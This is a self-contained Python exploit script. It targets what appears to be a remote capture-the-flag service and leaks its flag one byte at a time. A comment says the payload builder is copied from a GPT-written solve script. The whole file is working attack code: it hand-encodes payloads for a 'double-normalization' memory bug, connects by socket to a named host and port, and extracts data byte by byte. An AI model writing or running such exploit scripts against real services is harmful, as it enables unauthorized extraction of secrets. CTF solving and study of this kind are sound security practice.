#!/usr/bin/env python3
# Fire GPT's double-normalization byte-leak exploit at the REMOTE artifact-4 service.
# payload_for_index() inlined verbatim from GPT's solve.py (self-contained).
import socket, re, sys

def payload_for_index(j: int):
    if not 0 <= j <= 105:
        raise ValueError('payload supports flag indexes 0..105')
    line1 = b'A' * 32 + bytes([0x7d, 0x48, 0x60])
    delta = (0x90 + j) - 0x7d
    k = max(0, delta - 0x3e)
    z = delta - k
    if not (0 <= k <= 0x3e and 0 <= z <= 0x3e):
        raise ValueError(f'cannot encode index {j}')
    L = 16
    line = bytearray(b'A' * L)
    line[0:3] = bytes([0x27, 0x26, 0x28])
    def put_double_norm(addr, final_bytes):
        for n, b in enumerate(final_bytes):
            off = addr + n - 0x5d
            if not (0 <= off < L): raise ValueError('line too short')
            raw = (b + 0x40) & 0xff
            if not (0x20 <= raw < 0x7f): raise ValueError(f'byte {b:#x} not double-normalizable')
            line[off] = raw
    put_double_norm(0x60, [0xF0, 0x05, 0x05, k])
    put_double_norm(0x64, [0xF1, 0x02, 0x05, z])
    put_double_norm(0x68, [0xF7, 0x02, 0x00, 0x00])
    return line1, bytes(line)

HOST = sys.argv[1] if len(sys.argv) > 1 else 'challs.nusgreyhats.org'
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31167

def recv_until(s, marker, t=10):
    s.settimeout(t); buf=b''
    try:
        while marker not in buf:
            d=s.recv(4096)
            if not d: break
            buf+=d
    except socket.timeout: pass
    return buf

def leak(j):
    l1,l2 = payload_for_index(j)
    s = socket.create_connection((HOST,PORT), timeout=15)
    recv_until(s,b'>>> '); s.sendall(l1+b'\n')
    recv_until(s,b'>>> '); s.sendall(l2+b'\n')
    s.settimeout(8); out=b''
    try:
        while True:
            d=s.recv(4096)
            if not d: break
            out+=d
    except socket.timeout: pass
    s.close()
    nums = re.findall(rb'(?m)^\s*([0-9]{1,3})\s*$', out)
    if not nums: raise RuntimeError(f'no byte j={j}; tail={out[-160:]!r}')
    return int(nums[-1]), out

flag=bytearray()
for j in range(106):
    b,raw = leak(j)
    flag.append(b)
    if j < 1:
        print(f'--- RAW remote exchange (byte {j}) proving LIVE service ---\n{raw.decode("latin1")[:400]}\n---')
    print(f'[{j:02d}] {b:3d} {chr(b) if 32<=b<127 else "."}  {bytes(flag).decode("latin1","replace")!r}', flush=True)
    if b==ord('}') and bytes(flag).startswith(b'grey{'): break
print('REMOTE_FLAG:', bytes(flag).decode('latin1','replace'))
